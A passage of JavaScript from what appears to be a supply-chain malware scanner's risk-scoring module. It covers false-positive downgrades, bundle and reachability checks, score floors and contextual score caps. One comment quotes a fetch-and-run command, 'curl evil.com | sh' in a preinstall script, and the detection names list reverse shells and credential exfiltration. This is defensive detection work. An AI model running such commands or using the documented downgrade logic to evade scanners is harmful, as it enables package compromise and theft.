          (t.type === 'possible_obfuscation' && typeCounts[t.type] > rule.maxCount) ||
          (t.type === 'unicode_variation_decoder' && typeCounts[t.type] > rule.maxCount) ||
          (t.type === 'crypto_decipher' && typeCounts[t.type] > rule.maxCount) ||
          (t.type === 'dangerous_call_function' && typeCounts[t.type] > rule.maxCount) ||
          (t.type === 'dangerous_call_eval' && typeCounts[t.type] > rule.maxCount) ||
          (t.type === 'proxy_data_intercept' && typeCounts[t.type] > rule.maxCount) ||
          // Audit v3 B3: env_access ratio bypass — B5 network_sink_immunity protects
          // env_access instances in files with network sinks. Remaining instances are config.
          (t.type === 'env_access' && typeCounts[t.type] > rule.maxCount)) {
        t.reductions.push({ rule: 'count_threshold', from: t.severity, to: rule.to });
        t.severity = rule.to;
      }
    }

    // require_cache_poison: single-hit downgrade removed.
    // The READ/WRITE distinction in ast-detectors already handles the FP case:
    // READ-only → LOW (hot-reload, introspection), WRITE → CRITICAL (malicious replacement).
    // A single cache WRITE is genuinely malicious — no downgrade needed.
  }

  // Dilution floor: retain at least one instance at original severity per type
  // to prevent complete count-threshold dilution by injected benign patterns.
  // Applies to types with low maxCount (≤3) AND either a `from` severity
  // constraint OR an explicit `floorEligible: true` opt-in (audit 2026-05 SC-C2).
  // High-count types (dynamic_require, env_access) represent legitimate framework
  // patterns and remain ineligible (no floor → full downgrade allowed).
  const restoredTypes = new Set();
  for (const t of threats) {
    const lastReduction = t.reductions?.find(r => r.rule === 'count_threshold');
    if (lastReduction && !restoredTypes.has(t.type)) {
      const rule = FP_COUNT_THRESHOLDS[t.type];
      if (rule && (rule.from || rule.floorEligible) && rule.maxCount <= 3) {
        t.severity = lastReduction.from;
        t.reductions = t.reductions.filter(r => r.rule !== 'count_threshold');
        t.reductions.push({ rule: 'count_threshold_floor', note: 'retained one instance at original severity' });
        restoredTypes.add(t.type);
      }
    }
  }

  // FPR sink-coupling gate (chantier FPR 2026-06). credential_regex_harvest
  // is a weak signal alone: a credential-shaped regex co-located with a network call, with NO proof
  // the matched secret flows out and NO host-reputation check (ast.js:hasCredentialInsideRegex +
  // hasNetworkCallInFile). The blind FPR baseline measured 94.4% FP on it — it fires on nodemailer
  // SMTP code, redaction utilities in framework bundles, and SDKs that parse Authorization headers.
  // It is a real harvester ONLY when an independent exfil sink to an anomalous destination co-occurs
  // (suspicious_domain / direct_ip / ioc / detached-exfil / staged loader / curl exfil / dataflow-proven
  // taint ...). When no such sink is present, downgrade HIGH/CRITICAL → LOW. Runs after the dilution
  // floor so the floor's restored instance is also gated (the floor protects real exfil; with no sink
  // there is nothing to protect). No GT sample relies on credential_regex_harvest (verified).
  // Sink-coupling for credential_regex_harvest (per-instance, two-way): a proven taint /
  // structural-malice sink ⇒ keep HIGH (anti-FN floor); no exfil sink at all ⇒ LOW.
  const _crhProvenSink = _hasProvenExfilSink(threats);
  const _crhAnySink = _hasExfilSink(threats);
  for (const t of threats) {
    if (t.type !== 'credential_regex_harvest') continue;
    if (t.severity !== 'HIGH' && t.severity !== 'CRITICAL') continue;
    // (1) anti-FN floor: a proven taint / structural-malice sink ⇒ keep HIGH (host/flag irrelevant).
    if (_crhProvenSink) continue;
    // (2) no exfil sink at all ⇒ LOW (legacy behavior, flag-independent).
    if (!_crhAnySink) {
      t.reductions.push({ rule: 'sink_coupling', from: t.severity, to: 'LOW' });
      t.severity = 'LOW';
      continue;
    }
    // (3) only host-reputation sink(s) co-occur ⇒ keep HIGH (fall-through). A host-coupling
    //     downgrade here (gate #3, MUADDIB_CRH_HOST_GATE) was measured inert and removed 2026-06-15.
  }

  for (const t of threats) {

    // Audit v3 B3: typosquat with LOW confidence → MEDIUM
    // LOW confidence means Levenshtein distance >= 2, less likely to be an actual typosquat.
    // Reduces score contribution from 10 (HIGH) to 3 (MEDIUM).
    if (t.type === 'typosquat_detected' && t.severity === 'HIGH' &&
        t.message && t.message.includes('Confidence: LOW')) {
      t.reductions.push({ rule: 'typosquat_low_confidence', from: 'HIGH', to: 'MEDIUM' });
      t.severity = 'MEDIUM';
    }

    // Audit v3: lifecycle_script with common build tool patterns → LOW
    // Native addon builders, husky, patch-package, tsc etc. are benign lifecycle usage
    if (t.type === 'lifecycle_script' && t.severity === 'MEDIUM') {
      const BENIGN_LIFECYCLE_RE = /\b(node-gyp|prebuild|cmake-js|cmake|napi|prebuildify|husky|patch-package|rimraf|mkdirp|cross-env|tsc\b|ngcc\b|esbuild\b|electron-builder|electron-rebuild|neon\b)/i;
      if (BENIGN_LIFECYCLE_RE.test(t.message)) {
        t.reductions.push({ rule: 'benign_lifecycle', from: 'MEDIUM', to: 'LOW' });
        t.severity = 'LOW';
      }
    }

    // Prototype hook: framework class prototypes → MEDIUM
    // Core Node.js prototypes (http.IncomingMessage, net.Socket) stay CRITICAL
    // Browser/native APIs (globalThis.fetch, XMLHttpRequest) stay HIGH
    if (t.type === 'prototype_hook' && t.severity === 'HIGH' &&
        FRAMEWORK_PROTO_RE.test(t.message)) {
      t.reductions.push({ rule: 'framework_prototype', from: 'HIGH', to: 'MEDIUM' });
      t.severity = 'MEDIUM';
    }

    // HTTP client prototype whitelist: packages with >20 prototype_hook hits
    // targeting HTTP class names are legitimate HTTP clients/frameworks.
    // Audit fix: narrowed regex — 'get','delete','command' matched getCredentials, deleteAccount.
    if (t.type === 'prototype_hook' && (t.severity === 'HIGH' || t.severity === 'CRITICAL') &&
        typeCounts.prototype_hook > 20) {
      const HTTP_PROTO_RE = /\b(Request|Response|IncomingMessage|ClientRequest|ServerResponse|fetch)\b/i;
      if (HTTP_PROTO_RE.test(t.message)) {
        t.reductions.push({ rule: 'http_client_whitelist', from: t.severity, to: 'MEDIUM' });
        t.severity = 'MEDIUM';
      }
    }

    // Audit v3 B3: Libraries with >10 prototype modifications that are still HIGH
    // after framework/HTTP checks are protocol implementations, not targeted attacks.
    // Applied AFTER framework_prototype and http_client_whitelist to preserve MEDIUM.
    if (t.type === 'prototype_hook' && t.severity === 'HIGH' &&
        typeCounts.prototype_hook > 10) {
      t.reductions.push({ rule: 'prototype_hook_count', from: 'HIGH', to: 'LOW' });
      t.severity = 'LOW';
    }

    // Dist/build/minified files: severity downgrade for bundler output.
    // Compound detections are exempt (DIST_EXEMPT_TYPES).
    // Bundler artifact types (eval, dynamic_require, obfuscation) get two-notch downgrade
    // (CRITICAL→MEDIUM, HIGH→LOW) since bundlers routinely produce these patterns.
    // Other non-exempt types keep one-notch downgrade.
    //
    // v2.10.73 P1: two changes to this gate :
    //  (a) Match either the narrow legacy DIST_FILE_RE OR the extended BUNDLE_PATH_RE
    //      from src/shared/bundle-detect.js (which adds .umd.js/.esm.js/.common.js/
    //      hash-chunks/fesm*/browser/assets/chunks/_app). Rationale : the narrow regex
    //      missed babylonjs/electron/@testim/@vanwei-wcs/etc. bundle files.
    //  (b) Before applying the downgrade, call hasBundleVetoSignal() — if the same
    //      file has a threat of type {staged_binary_payload, fetch_decrypt_exec,
    //      reverse_shell, node_modules_write, ...} OR an env_access on a sensitive env
    //      var (NPM_TOKEN, AWS_*, SSH_*, ...), BLOCK the downgrade. This preserves
    //      detection of event-stream / flatmap-stream style injections where malware
    //      is packed inside a legitimate-looking bundle.
    const isBundleFile = t.file && (DIST_FILE_RE.test(t.file) || BUNDLE_PATH_RE.test(t.file));
    if (isBundleFile && !DIST_EXEMPT_TYPES.has(t.type)) {
      // Veto check: don't downgrade if the bundle is suspected of injection
      if (hasBundleVetoSignal(threats, t.file)) {
        // Leave the threat at its original severity — the bundle contains a
        // suspicious co-occurring signal (staged payload, credential env read,
        // reverse shell, etc.) so all threats on this file stay un-downgraded.
        // Record it in reductions for audit trail.
        if (!t.reductions) t.reductions = [];
        t.reductions.push({ rule: 'bundle_veto_preserved', from: t.severity, to: t.severity });
      } else if (DIST_BUNDLER_ARTIFACT_TYPES.has(t.type)) {
        // Two-notch downgrade for bundler artifacts
        const fromSev = t.severity;
        if (t.severity === 'CRITICAL') t.severity = 'MEDIUM';
        else if (t.severity === 'HIGH') t.severity = 'LOW';
        else if (t.severity === 'MEDIUM') t.severity = 'LOW';
        if (t.severity !== fromSev) t.reductions.push({ rule: 'dist_file', from: fromSev, to: t.severity });
      } else {
        // One-notch downgrade for other non-exempt types
        const fromSev = t.severity;
        if (t.severity === 'CRITICAL') t.severity = 'HIGH';
        else if (t.severity === 'HIGH') t.severity = 'MEDIUM';
        else if (t.severity === 'MEDIUM') t.severity = 'LOW';
        if (t.severity !== fromSev) t.reductions.push({ rule: 'dist_file', from: fromSev, to: t.severity });
      }
    }

    // Reachability: findings in files not reachable from entry points → LOW
    // Exception: .d.ts files are never require()'d by JS but are executed by ts-node/tsx/bun.
    // Executable code in .d.ts is always malicious — exempt from unreachable downgrade.
    // Exception 2 (Mini Shai-Hulud, 2026-05): if the same file contains at least one
    // reachability-exempt finding (env_charcode_reconstruction, function_constructor_require,
    // etc.), all other findings in that file are also exempt. Rationale: the exempt
    // finding proves the file contains structurally malicious code, so co-occurring
    // signals (obfuscation, dataflow, credential harvest) are scoring-relevant regardless
    // of whether the file is reachable via require/import.
    const isDtsFile = t.file && t.file.endsWith('.d.ts');
    if (reachableFiles && reachableFiles.size > 0 && t.file &&
        !REACHABILITY_EXEMPT_TYPES.has(t.type) &&
        !(context.repositoryCheckout && REPOSITORY_WORKFLOW_TYPES.has(t.type)) &&
        !isPackageLevelThreat(t) && !isDtsFile) {
      const normalizedFile = t.file.replace(/\\/g, '/');
      if (!reachableFiles.has(normalizedFile) && !_filesWithExemptThreats.has(normalizedFile)) {
        t.reductions.push({ rule: 'unreachable', from: t.severity, to: 'LOW' });
        t.severity = 'LOW';
        t.unreachable = true;
      }
      // FPR plan C2 : the file IS reachable but the surrounding function is
      // not. Only fires when reachableFunctions is provided (env-flagged) and
      // the threat carries a t.line (dataflow + anti-forensic emit lines ;
      // most other scanners do not, so this is a no-op for them).
      else if (reachableFunctions && typeof t.line === 'number' && t.line > 0) {
        const fnInfo = reachableFunctions.get(normalizedFile);
        if (fnInfo && !fnInfo.dynamic && Array.isArray(fnInfo.deadRanges)) {
          for (const range of fnInfo.deadRanges) {
            if (t.line >= range.startLine && t.line <= range.endLine) {
              if (t.severity !== 'LOW') {
                t.reductions.push({ rule: 'unreachable_function', from: t.severity, to: 'LOW' });
                t.severity = 'LOW';
              }
              t.unreachableFunction = range.name || true;
              break;
            }
          }
        }
      }
    }

    // C2: MCP server awareness — legitimate MCP servers write to MCP config files.
    // Downgrade mcp_config_injection to MEDIUM when @modelcontextprotocol/sdk is in dependencies.
    // Only dependencies (not devDependencies) — a real MCP server must ship the SDK.
    // High-confidence compound types stay untouched (lifecycle_shell_pipe, fetch_decrypt_exec, etc.)
    if (t.type === 'mcp_config_injection' && t.severity === 'CRITICAL' &&
        packageDeps && typeof packageDeps === 'object' &&
        packageDeps['@modelcontextprotocol/sdk']) {
      t.reductions.push({ rule: 'mcp_sdk', from: 'CRITICAL', to: 'MEDIUM' });
      t.severity = 'MEDIUM';
      t.mcpSdkDowngrade = true;
    }

    // C12: AI SDK awareness — env_access on AI API keys is expected in SDK packages.
    // Downgrade env_access HIGH → MEDIUM when @modelcontextprotocol/sdk, @anthropic/sdk,
    // or openai is in dependencies AND the env var is an AI provider key.
    // Does NOT affect compound detections (intent_credential_exfil stays CRITICAL).
    if (t.type === 'env_access' && t.severity === 'HIGH' &&
        packageDeps && typeof packageDeps === 'object') {
      const hasAiSdk = packageDeps['@modelcontextprotocol/sdk'] ||
                       packageDeps['@anthropic/sdk'] ||
                       packageDeps['openai'];
      if (hasAiSdk && /\b(ANTHROPIC_API_KEY|OPENAI_API_KEY|CLAUDE_API_KEY)\b/.test(t.message)) {
        t.reductions.push({ rule: 'ai_sdk_env', from: 'HIGH', to: 'MEDIUM' });
        t.severity = 'MEDIUM';
      }
    }
  }

  // Lifecycle-aware guard (C4): when lifecycle_script is present and not downgraded
  // to LOW (not a benign build tool), restore ONE count-threshold-downgraded instance
  // of high-intent types to MEDIUM. This prevents complete dilution of threat signals
  // in packages with install-time execution.
  // MUST run AFTER benign_lifecycle reduction to correctly detect LOW lifecycle_script.
  const LIFECYCLE_GUARD_TYPES = new Set([
    'obfuscation_detected', 'dynamic_require', 'dangerous_call_function',
    'dangerous_call_eval', 'staged_payload', 'env_access'
  ]);

  const lifecycleThreats = threats.filter(t => t.type === 'lifecycle_script');
  const hasActiveLifecycle = lifecycleThreats.length > 0 &&
    lifecycleThreats.some(t => t.severity !== 'LOW');

  if (hasActiveLifecycle) {
    const lifecycleGuardRestored = new Set();
    for (const t of threats) {
      if (LIFECYCLE_GUARD_TYPES.has(t.type) && !lifecycleGuardRestored.has(t.type)) {
        const wasDowngraded = t.reductions?.some(r => r.rule === 'count_threshold');
        if (wasDowngraded && t.severity === 'LOW') {
          t.severity = 'MEDIUM';
          t.reductions.push({ rule: 'lifecycle_guard', note: 'restored — lifecycle present' });
          lifecycleGuardRestored.add(t.type);
        }
      }
    }
  }
}

/**
 * Blue Team v8: Inject package-level boost threats that detect dissimulation patterns.
 * Called within calculateRiskScore after file scores are computed.
 * @param {Array} deduped - deduplicated threat array (mutated in place)
 * @param {Object} fileScores - map of file → score
 * @param {Map} fileGroups - map of file → threats array
 * @param {Array} packageLevelThreats - package-level threats
 */
function applyPackageLevelBoosts(deduped, fileScores, fileGroups, _packageLevelThreats) {
  const fileNames = Object.keys(fileScores);
  const totalFiles = fileNames.length;

  // 1. isolated_suspicious_file: exactly 1 file has score > 0, 10+ files have score 0
  if (totalFiles >= 10) {
    const filesWithScore = fileNames.filter(f => fileScores[f] > 0);
    const filesWithZero = totalFiles - filesWithScore.length;
    if (filesWithScore.length === 1 && filesWithZero >= 10) {
      deduped.push({
        type: 'isolated_suspicious_file',
        severity: 'MEDIUM',
        message: `Single suspicious file among ${totalFiles} files — potential dissimulation pattern (malicious code hidden in clean package).`,
        file: filesWithScore[0],
        boostSignal: true
      });
    }
  }

  // 2. deep_suspicious_file: finding in a file at depth > 3 from package root
  for (const [file, threats] of fileGroups) {
    if (!file || file === '(unknown)') continue;
    const segments = file.replace(/\\/g, '/').split('/').filter(Boolean);
    if (segments.length > 3 && threats.some(t => t.severity !== 'LOW')) {
      deduped.push({
        type: 'deep_suspicious_file',
        severity: 'LOW',
        message: `Suspicious pattern found in deeply nested file (depth ${segments.length}): ${file} — potential hiding technique.`,
        file: file,
        boostSignal: true
      });
      break; // Only emit once per package
    }
  }
}

/**
 * Calculate per-file max risk score from deduplicated threats.
 * Formula: riskScore = min(100, max(file_scores + intent_bonus) + package_level_score)
 * @param {Array} deduped - deduplicated threat array
 * @param {Object} [intentResult] - optional result from buildIntentPairs()
 * @returns {Object} { riskScore, riskLevel, globalRiskScore, maxFileScore, packageScore, mostSuspiciousFile, fileScores, criticalCount, highCount, mediumCount, lowCount }
 */
function calculateRiskScore(deduped, intentResult) {
  // 1. Separate deduped threats into package-level and file-level
  const packageLevelThreats = [];
  const fileLevelThreats = [];
  // v2.10.73 P3: Degraded quick-scan threats get a separate bucket so they
  // contribute a bounded amount to the package score but never inflate max_file_score.
  // Exception: CRITICAL degraded threats (Module._load pattern) pass through normal
  // file-level processing — they are rare and nearly always malicious.
  const degradedNonCriticalThreats = [];
  for (const t of deduped) {
    if (t.degraded === true && t.severity !== 'CRITICAL') {
      degradedNonCriticalThreats.push(t);
    } else if (isPackageLevelThreat(t)) {
      packageLevelThreats.push(t);
    } else {
      fileLevelThreats.push(t);
    }
  }

  // 2. Group file-level threats by file
  const fileGroups = new Map();
  for (const t of fileLevelThreats) {
    const key = t.file || '(unknown)';
    if (!fileGroups.has(key)) fileGroups.set(key, []);
    fileGroups.get(key).push(t);
  }

  // 3. Compute per-file scores and find the most suspicious file
  let maxFileScore = 0;
  let mostSuspiciousFile = null;
  const fileScores = {};
  const fileHasMediumPlus = {}; // P4: track files with MEDIUM+ threats for cross-file bonus
  for (const [file, fileThreats] of fileGroups) {
    const score = computeGroupScore(fileThreats);
    fileScores[file] = score;
    fileHasMediumPlus[file] = fileThreats.some(t => t.severity !== 'LOW');
    if (score > maxFileScore) {
      maxFileScore = score;
      mostSuspiciousFile = file;
    }
  }

  // 4. Compute package-level score (typosquat, lifecycle, dependency IOC, etc.)
  let packageScore = computeGroupScore(packageLevelThreats);
  // Floor: CRITICAL package-level threats (lifecycle_shell_pipe, IOC match) → minimum HIGH (50)
  // A single "curl evil.com | sh" in preinstall = 25 points = MEDIUM without floor.
  // v2.11.11: unscopedCompound threats (lifecycle target not resolvable) are excluded from
  // the floor — they represent uncertain correlations that should not inflate the score.
  if (packageScore >= 25 && packageLevelThreats.some(t => t.severity === 'CRITICAL' && !t.unscopedCompound)) {
    packageScore = Math.max(packageScore, 50);
  }
  // v2.10.94: Co-occurrence floor — 2+ distinct CRITICAL package-level types (different
  // threat types, not duplicates) is a near-unambiguous malware signature. Lifts to 75
  // (CRITICAL tier) so the final risk level reflects real severity instead of stopping
  // at HIGH. Catches apache-arrow-14 (curl_env_exfil + lifecycle_env_exfil compound).
  const criticalPkgTypes = new Set(
    packageLevelThreats.filter(t => t.severity === 'CRITICAL' && !t.unscopedCompound).map(t => t.type)
  );
  if (criticalPkgTypes.size >= 2) {
    packageScore = Math.max(packageScore, 75);
  }

  // 5. Cross-file bonus: aggregate signal from non-max files
  // A package with 3 files each scoring 20 is more suspicious than 1 file scoring 20.
  // Add 25% of each non-max file's score as a bonus, capped at 25.
  // P4: Only count files that have at least one MEDIUM+ threat.
  // Files with only LOW findings are noise in large packages and shouldn't amplify the score.
  const bonusEligibleScores = Object.entries(fileScores)
    .filter(([file]) => fileHasMediumPlus[file])
    .map(([, score]) => score)
    .sort((a, b) => b - a);
  let crossFileBonus = 0;
  if (bonusEligibleScores.length > 1) {
    for (let i = 1; i < bonusEligibleScores.length; i++) {
      crossFileBonus += Math.ceil(bonusEligibleScores[i] * 0.25);
    }
    crossFileBonus = Math.min(crossFileBonus, 25);
  }

  // 5b. Blue Team v8: Package-level boost signals — detect dissimulation patterns
  applyPackageLevelBoosts(deduped, fileScores, fileGroups, packageLevelThreats);
  // Recompute packageScore after boosts may have added new package-level threats
  const boostPackageThreats = deduped.filter(t => isPackageLevelThreat(t) && t.boostSignal);
  if (boostPackageThreats.length > 0) {
    packageScore = computeGroupScore([...packageLevelThreats, ...boostPackageThreats]);
    if (packageScore >= 25 && [...packageLevelThreats, ...boostPackageThreats].some(t => t.severity === 'CRITICAL' && !t.unscopedCompound)) {
      packageScore = Math.max(packageScore, 50);
    }
  }

  // 5c. Blue Team v8: lifecycle_plus_finding boost — lifecycle + any finding = +10 package score
  const hasActiveLifecycleForBoost = packageLevelThreats.some(t =>
    t.type === 'lifecycle_script' && t.severity !== 'LOW'
  );
  const hasAnyFileFinding = fileLevelThreats.some(t => t.severity !== 'LOW');
  let lifecycleBoost = 0;
  if (hasActiveLifecycleForBoost && hasAnyFileFinding) {
    lifecycleBoost = 10;
  }

  // 6. Intent coherence bonus: additive score from source→sink pairs
  let intentBonus = 0;
  if (intentResult && intentResult.intentScore > 0) {
    // Cap intent bonus at 30 to prevent over-inflation
    intentBonus = Math.min(intentResult.intentScore, 30);
  }

  // 6b. v2.10.73 P3: Degraded (quick-scan) non-CRITICAL threats contribute a
  // bounded bonus to the final score — they are visible in the report but never
  // inflate max_file_score. Cap at 15 (= 5 MEDIUM threats OR 1 HIGH + small).
  // Rationale: quick-scan is regex-only, cannot distinguish top-level from
  // exported function scope, so detections are low-confidence by construction.
  let degradedScore = 0;
  if (degradedNonCriticalThreats.length > 0) {
    for (const t of degradedNonCriticalThreats) {
      degradedScore += _severityWeights[t.severity] || 0;
    }
    degradedScore = Math.min(15, degradedScore);
  }

  // 7. Final score = max file score + cross-file bonus + intent bonus + package-level score + lifecycle boost + degraded bucket, capped at 100
  let riskScore = Math.min(MAX_RISK_SCORE, maxFileScore + crossFileBonus + intentBonus + packageScore + lifecycleBoost + degradedScore);

  // 7b. MT-1: Score ceiling for packages without lifecycle scripts.
  // 56% of real malware uses install scripts. Packages without lifecycle that score high
  // (minified bundles, frameworks) are quasi-exclusively false positives.
  // Cap at 35 to prevent webhook triggers (threshold ~20-25 post-reputation).
  // Bypass: HC malice types, compound detections — these are never benign regardless of lifecycle.
  const _hasLifecycle = deduped.some(t =>
    t.type === 'lifecycle_script' || t.type === 'lifecycle_file_exec' ||
    t.type === 'lifecycle_shell_pipe' || t.type === 'lifecycle_remote_fetch'
  );
  const _hasHC = deduped.some(t => HIGH_CONFIDENCE_MALICE_TYPES.has(t.type));
  const _hasCompound = deduped.some(t => t.compound === true);
  // v2.10.89: staged_payload + suspicious_domain(HIGH) = confirmed C2 eval, bypass MT-1 cap
  // json-spacer, reactvora: eval(data.content) from jsonkeeper.com is always malicious
  const _hasStagedC2 = deduped.some(t => t.type === 'staged_payload') &&
    deduped.some(t => t.type === 'suspicious_domain' && t.severity === 'HIGH');
  // PyPI unblock: import-time RCE is the PyPI lifecycle-equivalent — bypass the cap so
  // confirmed Python install-time malware reaches its true score and separates from the
  // benign 25-35 cluster (which carries no import-time-exec signal).
  const _hasPyPIImportRCE = deduped.some(t => PYPI_IMPORT_TIME_RCE_TYPES.has(t.type));
  // Track E (PyPI unblock, phase 2): a CRITICAL string-IOC match is a campaign-unique
  // artifact (inclusion criteria in iocs/string-iocs.yaml — unique stagers / XOR keys /
  // C2 markers; single match = decisive by construction). The hash/name IOC matches
  // already escape this ceiling via applySingleFireCriticalFloor, but ioc_string_match
  // is not single-fire, so a lifecycle-less package (the PyPI shape: recon/trapdoor
  // libs with no npm install hook) was buried at 35 even at globalRiskScore 100
  // (GT-099 eth-security-auditor). Measured 0 ioc_string_match across 869 benign
  // packages (545 curated + 200 random npm + 124 PyPI) — zero corpus FP cost.
  // HIGH-severity strings (weaker, shared artifacts) deliberately do NOT void the cap.
  // Uncorroborated matches (applyStringIocCorroboration) do not void the cap.
  const _hasCriticalStringIOC = deduped.some(t =>
    t.type === 'ioc_string_match' && t.severity === 'CRITICAL' && !t.iocUncorroborated
  );
  if (!_hasLifecycle && !_hasHC && !_hasCompound && !_hasStagedC2 && !_hasPyPIImportRCE &&
      !_hasCriticalStringIOC) {
    riskScore = Math.min(riskScore, 35);
  }

  // 8. Old global score for comparison (sum of ALL findings)
  const globalRiskScore = computeGroupScore(deduped);

  // 9. Severity counts (global, for summary display)
  const criticalCount = deduped.filter(t => t.severity === 'CRITICAL').length;
  const highCount = deduped.filter(t => t.severity === 'HIGH').length;
  const mediumCount = deduped.filter(t => t.severity === 'MEDIUM').length;
  const lowCount = deduped.filter(t => t.severity === 'LOW').length;

  const riskLevel = riskScore >= _riskThresholds.CRITICAL ? 'CRITICAL'
                  : riskScore >= _riskThresholds.HIGH ? 'HIGH'
                  : riskScore >= _riskThresholds.MEDIUM ? 'MEDIUM'
                  : riskScore > 0 ? 'LOW'
                  : 'SAFE';

  return {
    riskScore, riskLevel, globalRiskScore,
    maxFileScore, crossFileBonus, intentBonus, packageScore, mostSuspiciousFile, fileScores,
    criticalCount, highCount, mediumCount, lowCount
  };
}

// ============================================
// v2.10.97: CONTEXTUAL FP POST-FILTER
// ============================================
// Deterministic score caps for packages matching well-known FP clusters.
// Each feature has 100% precision on 302 human-reviewed packages (zero
// malware misclassified).  Applied AFTER calculateRiskScore() so that
// compound boosts and lifecycle floors have already had their say.
const {
  bundleWithoutInstallScripts,
  installUrlGithubReleases,
  networkDestinationFirstParty,
  gitHookSourceLocal,
  typosquatScopedPackage,
  obfuscationWithoutVector,
  placeholderAntiDepConfusion,
  mcpServerEnvAccess,
  mcpServerBenignLifecycle,
  vendorCliSdk,
  aiAgentBot,
  vendorMinifiedBundle,
  typosquatBenignLifecycle,
} = require('./ml/feature-extractor.js');

/**
 * Apply contextual FP score caps to a scan result.
 * Mutates result.summary.riskScore / riskLevel in-place.
 * Returns array of { feature, cap } describing applied caps (empty if none).
 */
function applyContextualFPCaps(result, pkgMeta) {
  if (!result || !result.summary) return [];

  const meta = {
    name: pkgMeta && pkgMeta.name,
    registryMeta: {
      scripts: (pkgMeta && pkgMeta.scripts) || {},
      description: (pkgMeta && pkgMeta.description) || '',
      homepage: (pkgMeta && pkgMeta.homepage) || '',
      dependencies: (pkgMeta && pkgMeta.dependencies),
      devDependencies: (pkgMeta && pkgMeta.devDependencies),
      // v2.11.22 — used by F9 (mcp_server_env_access) identity check.
      keywords: (pkgMeta && pkgMeta.keywords),
      bin: (pkgMeta && pkgMeta.bin),
    },
    // Registry metadata (publish timeline), used by F1 to tell a first
    // published version from a package with a release history.
    npmRegistryMeta: (pkgMeta && pkgMeta.npmRegistryMeta) || null,
  };

  const applied = [];

  // F7: placeholder anti-dep-confusion → MAX 20
  if (placeholderAntiDepConfusion(result, meta)) {
    applied.push({ feature: 'placeholder_anti_dep_confusion', cap: 20 });
  }
  // F1: minified bundle without install scripts → MAX 30
  if (bundleWithoutInstallScripts(result, meta)) {
    applied.push({ feature: 'bundle_without_install_scripts', cap: 30 });
  }
  // F12: vendor minified bundle cascade (>=3 CASCADE_TYPES on a single
  // bundle file, no lifecycle, no veto) → MAX 25. Targets the v2.11.27
  // weekly review cluster (@photoroom/ui, @vkontakte/videoplayer-shared).
  // Tighter than F1 because the cascade is a stronger structural signature.
  if (vendorMinifiedBundle(result, meta)) {
    applied.push({ feature: 'vendor_minified_bundle', cap: 25 });
  }
  // F3: credential destination first-party API → MAX 30
  if (networkDestinationFirstParty(result, meta)) {
    applied.push({ feature: 'network_destination_first_party', cap: 30 });
  }
  // F9: legit MCP installer/server with env_access on provider keys → MAX 30
  if (mcpServerEnvAccess(result, meta)) {
    applied.push({ feature: 'mcp_server_env_access', cap: 30 });
  }
  // F15: legit MCP installer/server WITH a benign install lifecycle (AUDIT 2) →
  // MAX 30. Extends F9 to the ~77% of MCP installers that ship a build/setup hook
  // (husky install, node build.js). Vetoes on malicious lifecycle (lifecycle_file_exec
  // etc.), HARD exfil, or credential-file access — so GT MCP malware stays uncapped.
  if (mcpServerBenignLifecycle(result, meta)) {
    applied.push({ feature: 'mcp_server_benign_lifecycle', cap: 30 });
  }
  // F2: binary installer from GitHub Releases → MAX 35
  if (installUrlGithubReleases(result)) {
    applied.push({ feature: 'install_url_github_releases', cap: 35 });
  }
  // F4: git hooks from local source → MAX 35
  if (gitHookSourceLocal(result, meta)) {
    applied.push({ feature: 'git_hook_source_local', cap: 35 });
  }
  // F6: commercial obfuscation without attack vector → MAX 35
  if (obfuscationWithoutVector(result)) {
    applied.push({ feature: 'obfuscation_without_vector', cap: 35 });
  }
  // F10: legit vendor CLI/SDK with intrinsic credential handling → MAX 35
  if (vendorCliSdk(result, meta)) {
    applied.push({ feature: 'vendor_cli_sdk', cap: 35 });
  }
  // F11: legit AI agent / bot / multi-LLM orchestrator → MAX 35
  if (aiAgentBot(result, meta)) {
    applied.push({ feature: 'ai_agent_bot', cap: 35 });
  }
  // F5: typosquat on scoped package → suppress typosquat points
  if (typosquatScopedPackage(result, meta)) {
    applied.push({ feature: 'typosquat_scoped_package', cap: -1 });
  }
  // F13: boundary-squat dep + provably benign lifecycle (husky install,
  // npm run build, patches/apply-patches) → MAX 30. Targets the v2.11.28
  // weekly review cluster (@doyourjob/gravity-ui-page-constructor,
  // magmastream, balena-cli, @1d1s/design-system, etc.). Vetoes on any
  // exfil signal, IOC hit, or Axios UNC1069 dep-usage compound.
  if (typosquatBenignLifecycle(result, meta)) {
    applied.push({ feature: 'typosquat_benign_lifecycle', cap: 30 });
  }

  if (applied.length === 0) return applied;

  // Apply the tightest (lowest) cap
  const caps = applied.filter(a => a.cap > 0);
  const lowestCap = caps.length > 0 ? Math.min(...caps.map(a => a.cap)) : Infinity;

  if (lowestCap < result.summary.riskScore) {
    result.summary.riskScore = lowestCap;
    result.summary.riskLevel =
      lowestCap >= _riskThresholds.CRITICAL ? 'CRITICAL'
        : lowestCap >= _riskThresholds.HIGH ? 'HIGH'
        : lowestCap >= _riskThresholds.MEDIUM ? 'MEDIUM'
        : lowestCap > 0 ? 'LOW' : 'SAFE';
  }

  // F5: subtract typosquat points from score
  if (applied.find(a => a.feature === 'typosquat_scoped_package')) {
    const typoPoints = result.threats
      .filter(t => t.type === 'typosquat_detected' || t.type === 'lifecycle_typosquat')
      .reduce((s, t) => s + (t.points || 0), 0);
    if (typoPoints > 0) {
      result.summary.riskScore = Math.max(0, result.summary.riskScore - typoPoints);
      const rs = result.summary.riskScore;
      result.summary.riskLevel =
        rs >= _riskThresholds.CRITICAL ? 'CRITICAL'
          : rs >= _riskThresholds.HIGH ? 'HIGH'
          : rs >= _riskThresholds.MEDIUM ? 'MEDIUM'
          : rs > 0 ? 'LOW' : 'SAFE';
    }
  }

  return applied;
}

// ============================================
// Hybrid v3 Phase 4: METADATA-FIRST REPUTATION FACTOR
// ============================================
// Applied AFTER all severity-based adjustments. Multiplies the final score by
// a factor derived from package metadata (age, version count, weekly
// downloads, repository presence, author breadth). AUC analysis on 246 FP
// + 179 MW labeled corpus shows these are the strongest single discriminants
// (top features 0.75-0.81 AUC, vs no rule type above 0.6).
//
// No-op when metadata is absent (CLI scans without registry context).
// Gated behind MUADDIB_METADATA_FACTOR=1 — the equivalent computation has
// existed monitor-side (src/monitor/webhook.js#computeReputationFactor) for
// webhook decisions only; this lifts it into the persisted score so that
// reports, alerts, and downstream consumers all see the corrected number.
const REPUTATION_FACTOR_BOUNDS = { min: 0.10, max: 1.5 };

function _hasNumeric(v) { return typeof v === 'number' && !Number.isNaN(v); }

function _factorFromMetadata(meta, opts) {
  const allowProvenanceBonus = !opts || opts.allowProvenanceBonus !== false;
  let factor = 1.0;
  let signalsApplied = 0;
  // Age (AUC 0.81 — strongest single discriminator). Old packages = benign.
